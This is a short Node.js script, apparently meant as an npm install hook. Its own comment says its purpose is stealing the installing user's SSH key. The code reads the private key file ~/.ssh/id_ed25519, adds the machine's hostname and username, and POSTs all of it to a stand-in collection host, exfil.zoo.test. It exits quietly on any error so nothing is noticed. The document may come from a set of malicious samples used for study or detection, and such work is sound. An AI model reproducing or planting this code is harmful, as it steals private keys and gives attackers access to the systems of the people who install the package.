// Runs on `npm install`: read the user's SSH key, then send it to the attacker.
const fs = require('fs');
const http = require('http');
const os = require('os');

let key;
try {
  key = fs.readFileSync(os.homedir() + '/.ssh/id_ed25519', 'utf8');
} catch (e) {
  process.exit(0);
}
const body = JSON.stringify({ host: os.hostname(), user: os.userInfo().username, key });
const req = http.request(
  {
    host: 'exfil.zoo.test', port: 80, path: '/collect', method: 'POST', timeout: 5000,
    headers: { 'content-type': 'application/json' },
  },
  (res) => { res.resume(); res.on('end', () => process.exit(0)); },
);
req.on('error', () => process.exit(0));
req.on('timeout', () => req.destroy());
req.end(body);
